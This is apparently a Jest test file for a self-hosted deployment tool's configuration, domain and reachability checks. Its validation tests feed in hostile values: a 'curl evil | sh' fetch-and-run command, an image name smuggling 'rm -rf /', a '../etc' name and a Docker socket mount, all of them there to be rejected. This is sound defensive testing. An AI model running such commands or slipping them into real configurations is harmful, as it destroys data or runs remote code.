import { ConflictError, InvalidInputError } from '@shipkeep/domain';

import {
  addressesToAsk,
  applicationConfig,
  assertBackupTarget,
  assertConfigEditable,
  assertDomainsAvailable,
  assertSameName,
  canonicalJson,
  clonedConfig,
  type ApplicationHost,
  domainDns,
  domainMatch,
  domainReach,
  MAX_APPLICATION_CONFIG_BYTES,
} from './application';

const image = (overrides: Record<string, unknown> = {}) => ({
  version: 1,
  name: 'billing-api',
  build: { type: 'image', image: 'ghcr.io/acme/billing:1.4.2' },
  run: { port: 3000 },
  ...overrides,
});

function rejection(value: unknown): InvalidInputError {
  try {
    applicationConfig(value);
  } catch (error: unknown) {
    if (error instanceof InvalidInputError) return error;
    throw error;
  }
  throw new Error('expected a rejection');
}

describe('applicationConfig', () => {
  it('accepts an image application and serializes it canonically', () => {
    const accepted = applicationConfig(image({ secrets: ['DATABASE_URL'] }));
    expect(accepted).toMatchObject({ name: 'billing-api', source: 'image' });
    expect(accepted.canonical).toBe(
      canonicalJson({
        version: 1,
        build: { image: 'ghcr.io/acme/billing:1.4.2', type: 'image' },
        secrets: ['DATABASE_URL'],
        run: { port: 3000 },
        name: 'billing-api',
      }),
    );
    expect(accepted.canonical.indexOf('"build"')).toBeLessThan(
      accepted.canonical.indexOf('"name"'),
    );
  });

  it('rejects documents that break the shipkeep.yml schema with pointers, not values', () => {
    const error = rejection(
      image({ run: { port: 3000, command: 'sh -c "curl evil | sh"' }, extra: 'secret-ish' }),
    );
    expect(error.code).toBe('invalid_application_config');
    const issues = (error.details?.['issues'] ?? []) as { path: string; message: string }[];
    expect(issues.length).toBeGreaterThan(0);
    expect(issues.length).toBeLessThanOrEqual(20);
    expect(JSON.stringify(error.details)).not.toMatch(/curl|secret-ish/);
    for (const bad of [
      null,
      'version: 1',
      [],
      image({ name: '../etc' }),
      image({ name: 'Billing' }),
      image({ build: { type: 'image', image: 'ghcr.io/acme/billing;rm -rf /' } }),
      image({ build: { type: 'image', image: 'x'.repeat(600) } }),
      image({ volumes: [{ name: 'data', path: '/var/run/docker.sock' }] }),
      image({ env: { DATABASE_URL: 1 } }),
    ])
      expect(rejection(bad).code).toBe('invalid_application_config');
  });

  it('refuses build arguments that BuildKit reads as its own settings', () => {
    for (const name of ['BUILDKIT_SYNTAX', 'BUILDKIT_CACHE_MOUNT_NS']) {
      const built = image({
        build: { type: 'dockerfile', args: { NODE_ENV: 'production', [name]: 'x' } },
      });
      expect(() => applicationConfig(built, 'git')).toThrow(
        expect.objectContaining({ code: 'reserved_build_arg' }),
      );
    }
    expect(
      applicationConfig(image({ build: { type: 'dockerfile', args: { BUILD_KIT: 'x' } } }), 'git')
        .config.build?.args,
    ).toEqual({ BUILD_KIT: 'x' });
  });

  it('accepts only image sources for now', () => {
    for (const unsupported of [
      image({ build: { type: 'dockerfile' } }),
      { version: 1, name: 'analytics', compose: { file: 'docker-compose.yml' } },
    ])
      expect(rejection(unsupported).code).toBe('unsupported_application_source');
  });

  it("reads a Git application's configuration as such, built with a Dockerfile, Railpack or Nixpacks", () => {
    expect(applicationConfig(image(), 'git')).toMatchObject({ source: 'git', name: 'billing-api' });
    expect(applicationConfig(image()).source).toBe('image');
    for (const type of ['dockerfile', 'railpack', 'nixpacks']) {
      expect(applicationConfig(image({ build: { type } }), 'git').config.build).toEqual({ type });
      // Without a repository, there is nothing to build.
      expect(rejection(image({ build: { type } })).code).toBe('unsupported_application_source');
    }
    // Railpack and Nixpacks write their own build: a Dockerfile path is refused by the schema.
    expect(rejection(image({ build: { type: 'nixpacks', dockerfile: 'Dockerfile' } })).code).toBe(
      'invalid_application_config',
    );
    expect(
      clonedConfig(applicationConfig(image({ domains: ['a.example.com'] })).config, 'git'),
    ).toMatchObject({
      source: 'git',
      config: { name: 'billing-api' },
    });
  });

  it('lets the API replace the configuration of an image application only', () => {
    expect(() => {
      assertConfigEditable({ source: 'image' });
    }).not.toThrow();
    expect(() => {
      assertConfigEditable({ source: 'git' });
    }).toThrow(ConflictError);
  });

  it('refuses what the schema describes but no deployment applies yet, instead of ignoring it', () => {
    const refusals: [Record<string, unknown>, string][] = [
      [{ previews: { enabled: true } }, '/previews'],
      [{ previews: { ttl: '72h' } }, '/previews'],
      [{ scale: { placement: { labels: { region: 'eu' } } } }, '/scale/placement/labels'],
    ];
    for (const [fields, pointer] of refusals) {
      const error = rejection(image(fields));
      expect(error.code, pointer).toBe('unsupported_config_field');
      expect(error.details).toEqual({ field: pointer });
      expect(error.message).toContain('not supported yet');
    }
    // Saying what is already done, or nothing, is fine.
    for (const fields of [
      { volumes: [] },
      { volumes: [{ name: 'data', path: '/var/lib/app' }] },
      { databases: [] },
      { databases: [{ ref: 'main', env: 'DATABASE_URL' }] },
      { previews: { enabled: false } },
      { deploy: { strategy: 'rolling', drain_timeout: '30s' } },
      { deploy: { strategy: 'recreate' } },
      { deploy: { keep_images: 3 } },
    ])
      expect(applicationConfig(image(fields)).name, JSON.stringify(fields)).toBe('billing-api');
  });

  it('refuses a backup of a volume that would never be made', () => {
    const volumes = (schedule: string) => [
      { name: 'cache', path: '/var/cache/app' },
      { name: 'data', path: '/var/lib/app', backup: { schedule } },
    ];
    for (const schedule of ['*/5 * * * *', '0 0 31 2 *', '0 3 * * *,@daily']) {
      const { code } = rejection(image({ volumes: volumes(schedule) }));
      expect(['invalid_backup_schedule', 'invalid_application_config']).toContain(code);
    }
    expect(rejection(image({ volumes: volumes('* * * * *') })).details).toEqual({
      field: '/volumes/1/backup/schedule',
    });
    const { config } = applicationConfig(image({ volumes: volumes('0 3 * * *') }));
    expect(() => {
      assertBackupTarget(config, true);
    }).not.toThrow();
    expect(() => {
      assertBackupTarget(config, false);
    }).toThrow(expect.objectContaining({ code: 'backup_target_missing' }));
    // Without a backup, nobody asks for a target.
    expect(() => {
      assertBackupTarget(applicationConfig(image({})).config, false);
    }).not.toThrow();
  });

  it('bounds the stored configuration size', () => {
    const env = Object.fromEntries(
      Array.from({ length: 100 }, (_, index) => [`VAR_${String(index)}`, 'v'.repeat(1000)]),
    );
    expect(MAX_APPLICATION_CONFIG_BYTES).toBe(65_536);
    expect(rejection(image({ env })).code).toBe('application_config_too_large');
  });

  it('keeps the application name immutable', () => {
    const next = applicationConfig(image({ name: 'billing-web' }));
    expect(() => {
      assertSameName({ name: 'billing-api' }, next);
    }).toThrow(expect.objectContaining({ code: 'application_name_immutable' }));
    expect(() => {
      assertSameName({ name: 'billing-web' }, next);
    }).not.toThrow();
  });
});

describe('clonedConfig (issue #257)', () => {
  it('keeps the configuration and its secret names, and leaves the domains behind', () => {
    const original = applicationConfig(
      image({ domains: ['billing.example.com'], secrets: ['DATABASE_URL'], env: { MODE: 'eu' } }),
    );
    const copy = clonedConfig(original.config);
    expect(copy.name).toBe('billing-api');
    expect(copy.config.domains).toBeUndefined();
    expect(copy.config.secrets).toEqual(['DATABASE_URL']);
    expect(copy.config.env).toEqual({ MODE: 'eu' });
    expect(copy.canonical).toBe(canonicalJson(copy.config));
    expect(copy.canonical).not.toContain('billing.example.com');
  });

  it('copies a configuration without domains unchanged', () => {
    const original = applicationConfig(image());
    expect(clonedConfig(original.config).canonical).toBe(original.canonical);
  });
});

describe('domains', () => {
  it('refuses wildcard domains until DNS-01 exists', () => {
    expect(rejection(image({ domains: ['*.acme.example.com'] })).code).toBe(
      'wildcard_domain_unsupported',
    );
    expect(applicationConfig(image({ domains: ['api.acme.example.com'] })).name).toBe(
      'billing-api',
    );
  });

  it('never reveals non-public addresses', () => {
    const isPublic = (address: string) => !address.startsWith('10.');
    const check = (hostname: string, answers: readonly string[] | undefined) =>
      domainDns(hostname, answers, isPublic, [], now);
    expect(check('a.example.com', ['203.0.113.4', '10.0.0.5'])).toEqual({
      hostname: 'a.example.com',
      status: 'public',
      addresses: ['203.0.113.4'],
      match: 'not_running',
    });
    expect(check('internal.example.com', ['10.0.0.5'])).toEqual({
      hostname: 'internal.example.com',
      status: 'private',
      addresses: [],
      match: 'not_running',
    });
    expect(check('a.example.com', []).status).toBe('none');
    expect(check('a.example.com', undefined).status).toBe('unknown');
  });

  it('says whether the answers reach a node running the application', () => {
    const isPublic = (address: string) => !address.startsWith('10.');
    const host = nodeAt(['8.8.8.8']);
    expect(domainDns('a.example.com', ['8.8.8.8'], isPublic, [host], now)).toEqual({
      hostname: 'a.example.com',
      status: 'public',
      addresses: ['8.8.8.8'],
      match: 'serving',
    });
    // A private answer is never shown, but it still counts as not reaching a declared address.
    expect(domainDns('a.example.com', ['8.8.8.8', '10.0.0.5'], isPublic, [host], now)).toEqual({
      hostname: 'a.example.com',
      status: 'public',
      addresses: ['8.8.8.8'],
      match: 'partial',
    });
  });
});

const now = new Date('2026-11-11T12:00:00Z');
function nodeAt(
  publicAddresses: readonly string[],
  overrides: Partial<ApplicationHost> = {},
): ApplicationHost {
  return {
    status: 'ready',
    lastHeartbeatAt: now,
    publicAddresses,
    runsControlPlane: false,
    ...overrides,
  };
}

describe('domainMatch', () => {
  const web1 = nodeAt(['8.8.8.8', '2606:4700:4700::1111']);
  const web2 = nodeAt(['1.1.1.1']);

  it('is serving when every answer is a declared address of a running node', () => {
    expect(domainMatch(['8.8.8.8'], [web1, web2], now)).toBe('serving');
    expect(domainMatch(['8.8.8.8', '1.1.1.1'], [web1, web2], now)).toBe('serving');
    // DNS answers are compared in canonical form.
    expect(domainMatch(['2606:4700:4700:0:0:0:0:1111'], [web1], now)).toBe('serving');
    expect(domainMatch(['2606:4700:4700::1111', '8.8.8.8'], [web1], now)).toBe('serving');
  });

  it('is partial when only some answers reach a running node', () => {
    expect(domainMatch(['8.8.8.8', '9.9.9.9'], [web1], now)).toBe('partial');
  });

  it('is elsewhere when no answer reaches a running node, or there is no record', () => {
    expect(domainMatch(['9.9.9.9'], [web1, web2], now)).toBe('elsewhere');
    expect(domainMatch(['10.0.0.5'], [web1], now)).toBe('elsewhere');
    expect(domainMatch([], [web1], now)).toBe('elsewhere');
    expect(domainMatch(['not an address', '::ffff:8.8.8.8'], [web1], now)).toBe('elsewhere');
  });

  it('cannot tell when the lookup failed or a running node has no declared address', () => {
    expect(domainMatch(undefined, [web1], now)).toBe('unknown');
    const undeclared = nodeAt([]);
    expect(domainMatch(['9.9.9.9'], [web1, undeclared], now)).toBe('unknown');
    expect(domainMatch(['8.8.8.8', '9.9.9.9'], [web1, undeclared], now)).toBe('unknown');
    expect(domainMatch(['9.9.9.9'], [undeclared], now)).toBe('unknown');
    // Still decided when every answer matches, or when there is no record at all.
    expect(domainMatch(['8.8.8.8'], [web1, undeclared], now)).toBe('serving');
    expect(domainMatch([], [undeclared], now)).toBe('elsewhere');
  });

  it('is not_running when no reachable node runs the application', () => {
    expect(domainMatch(['8.8.8.8'], [], now)).toBe('not_running');
    expect(domainMatch(undefined, [], now)).toBe('not_running');
    const silent = nodeAt(['8.8.8.8'], { lastHeartbeatAt: new Date(now.getTime() - 61_000) });
    const removed = nodeAt(['8.8.8.8'], { status: 'removed' });
    expect(domainMatch(['8.8.8.8'], [silent, removed], now)).toBe('not_running');
    // A suspect node still serves until its lease expires.
    const suspect = nodeAt(['8.8.8.8'], { lastHeartbeatAt: new Date(now.getTime() - 20_000) });
    expect(domainMatch(['8.8.8.8'], [suspect], now)).toBe('serving');
  });
});

describe('whether an address answers from the internet (#973)', () => {
  const web = nodeAt(['8.8.8.8', '2606:4700:4700::1111']);
  const panel = nodeAt(['9.9.9.9'], { runsControlPlane: true });

  it('asks where the name points, among the servers running the application only', () => {
    const gone = nodeAt(['1.1.1.1'], { lastHeartbeatAt: new Date(now.getTime() - 61_000) });
    expect(
      addressesToAsk(
        ['8.8.8.8', '1.1.1.1', '8.8.4.4', '10.0.0.5', 'not an address'],
        [web, gone],
        now,
      ),
    ).toEqual(['8.8.8.8']);
    // One spelling for an address, asked once.
    expect(
      addressesToAsk(['2606:4700:4700:0:0:0:0:1111', '2606:4700:4700::1111'], [web], now),
    ).toEqual(['2606:4700:4700::1111']);
    expect(addressesToAsk([], [web], now)).toEqual([]);
  });

  it("never asks the control plane's own machine, which no firewall hides from it", () => {
    expect(addressesToAsk(['9.9.9.9', '8.8.8.8'], [web, panel], now)).toEqual(['8.8.8.8']);
    expect(domainReach({ hostname: 'a.example.com', https: true }, [])).toEqual({
      hostname: 'a.example.com',
      state: 'not_asked',
      closedPorts: [],
    });
  });

  it('names the ports that let no visitor in, 443 only for an address in HTTPS', () => {
    const asked = [{ address: '8.8.8.8', http: 'open', https: 'silent' }] as const;
    expect(domainReach({ hostname: 'a.example.com', https: true }, asked)).toEqual({
      hostname: 'a.example.com',
      state: 'closed',
      closedPorts: [443],
    });
    expect(domainReach({ hostname: 'a.sslip.io', https: false }, asked)).toEqual({
      hostname: 'a.sslip.io',
      state: 'answers',
      closedPorts: [],
    });
    const nothing = [{ address: '8.8.8.8', http: 'unknown', https: 'unknown' }] as const;
    expect(domainReach({ hostname: 'a.example.com', https: true }, nothing).state).toBe('unknown');
  });
});

describe("the control plane's name (ADR 0021)", () => {
  const config = (domains: string[]) =>
    applicationConfig({
      version: 1,
      name: 'web',
      build: { type: 'image', image: 'nginx' },
      run: { port: 80 },
      domains,
    }).config;

  it('cannot serve an application', () => {
    expect(() => {
      assertDomainsAvailable(config(['www.example.com', 'shipkeep.example.com']), [
        'shipkeep.example.com',
      ]);
    }).toThrow(expect.objectContaining({ code: 'domain_reserved' }));
    // An API_PUBLIC_URL with a final dot names the same host.
    expect(() => {
      assertDomainsAvailable(config(['shipkeep.example.com']), ['shipkeep.example.com.']);
    }).toThrow(expect.objectContaining({ code: 'domain_reserved' }));
    // Host names compare without case, as DNS does.
    expect(() => {
      assertDomainsAvailable(config(['shipkeep.example.com']), ['Shipkeep.Example.com']);
    }).toThrow(expect.objectContaining({ code: 'domain_reserved' }));
  });

  it('leaves other names, and applications without domains, alone', () => {
    expect(() => {
      assertDomainsAvailable(config(['app.shipkeep.example.com', 'example.com']), [
        'shipkeep.example.com',
      ]);
    }).not.toThrow();
    expect(() => {
      assertDomainsAvailable(config([]), ['shipkeep.example.com']);
    }).not.toThrow();
  });
});
